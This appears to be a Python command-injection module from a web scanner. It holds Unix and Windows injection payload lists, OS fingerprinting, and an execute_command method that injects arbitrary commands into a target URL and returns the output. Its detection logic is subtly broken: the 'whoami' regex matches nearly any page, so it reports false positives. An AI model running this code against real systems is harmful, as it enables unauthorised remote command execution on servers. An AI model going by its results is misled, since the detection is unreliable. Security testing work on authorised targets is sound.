import requests
import urllib3
import re
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class RCE:
    """
    Advanced Remote Code Execution detection module.
    Tests for command injection in various forms.
    """
    
    def __init__(self, url, print_func=None):
        self.url = url
        self.print_func = print_func or (lambda x, c='white': print(x))
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        
        # Command injection payloads
        self.unix_payloads = [
            ";id",
            "|id",
            "`id`",
            "$(id)",
            "&&id",
            "||id",
            ";whoami",
            "|whoami",
            "`whoami`",
            "$(whoami)",
            ";uname -a",
            "|uname -a"
        ]
        
        self.windows_payloads = [
            "&whoami",
            "|whoami",
            "&&whoami",
            ";whoami",
            "%0awhoami",
            "`whoami`"
        ]
        
        # Evidence patterns
        self.unix_patterns = {
            'id': r'uid=\d+',
            'whoami': r'[a-z_][a-z0-9_-]{0,31}',
            'uname': r'Linux|Unix|Darwin'
        }
        
        self.windows_patterns = {
            'whoami': r'[a-zA-Z0-9\\-_]+\\[a-zA-Z0-9\\-_]+',
        }
    
    def check(self):
        """
        Quick check if potentially vulnerable to RCE.
        
        Returns:
            bool: True if potentially vulnerable
        """
        parsed = urlparse(self.url)
        params = parse_qs(parsed.query)
        
        # Try with cmd parameter
        test_payloads = [";id", "|whoami", "`id`"]
        for payload in test_payloads:
            test_url = f"{self.url}?cmd={payload}"
            if self._test_single_payload(test_url):
                return True
        
        # Test existing parameters
        if params:
            for param_name in params.keys():
                if self._test_parameter(param_name):
                    return True
        
        return False
    
    def _test_parameter(self, param_name):
        """Test a specific parameter for RCE."""
        # Try Unix payloads
        for payload in self.unix_payloads:
            modified_url = self._modify_parameter(param_name, payload)
            if self._test_single_payload(modified_url):
                return True
        
        # Try Windows payloads
        for payload in self.windows_payloads:
            modified_url = self._modify_parameter(param_name, payload)
            if self._test_single_payload(modified_url):
                return True
        
        return False
    
    def _test_single_payload(self, test_url):
        """Test a single URL/payload combination."""
        try:
            response = self.session.get(test_url, timeout=10, verify=False)
            
            # Check for Unix command output
            for cmd, pattern in self.unix_patterns.items():
                if re.search(pattern, response.text):
                    return True
            
            # Check for Windows command output
            for cmd, pattern in self.windows_patterns.items():
                if re.search(pattern, response.text):
                    return True
            
        except Exception:
            pass
        
        return False
    
    def _modify_parameter(self, param_name, payload):
        """Modify a specific parameter with a payload."""
        parsed = urlparse(self.url)
        params = parse_qs(parsed.query)
        
        if param_name in params:
            params[param_name] = [payload]
        else:
            params[param_name] = [payload]
        
        new_query = urlencode(params, doseq=True)
        return urlunparse((
            parsed.scheme,
            parsed.netloc,
            parsed.path,
            parsed.params,
            new_query,
            parsed.fragment
        ))
    
    def detect_os(self):
        """
        Detect the operating system of the target.
        
        Returns:
            str: 'Unix', 'Windows', or 'Unknown'
        """
        # Try Unix detection
        unix_cmds = [";uname", "|uname -a", "`uname`"]
        for cmd in unix_cmds:
            try:
                response = self.session.get(f"{self.url}{cmd}", timeout=10, verify=False)
                if re.search(r'Linux|Unix|Darwin', response.text):
                    return "Unix/Linux"
            except:
                continue
        
        # Try Windows detection
        windows_cmds = [";ver", "|ver", "&ver"]
        for cmd in windows_cmds:
            try:
                response = self.session.get(f"{self.url}{cmd}", timeout=10, verify=False)
                if re.search(r'Windows|Microsoft', response.text, re.IGNORECASE):
                    return "Windows"
            except:
                continue
        
        return "Unknown"
    
    def execute_command(self, command):
        """
        Execute a command if RCE is possible.
        
        Args:
            command: Command to execute
        
        Returns:
            str: Command output or error message
        """
        injection_methods = [";", "|", "&&", "||", "`", "$()"]
        
        for method in injection_methods:
            if method in ["`", "$()"]:
                if method == "`":
                    payload = f"`{command}`"
                else:
                    payload = f"$({command})"
            else:
                payload = f"{method}{command}"
            
            try:
                response = self.session.get(f"{self.url}{payload}", timeout=10, verify=False)
                if len(response.text) > 50:  # Got some output
                    return response.text
            except:
                continue
        
        return "Command execution failed"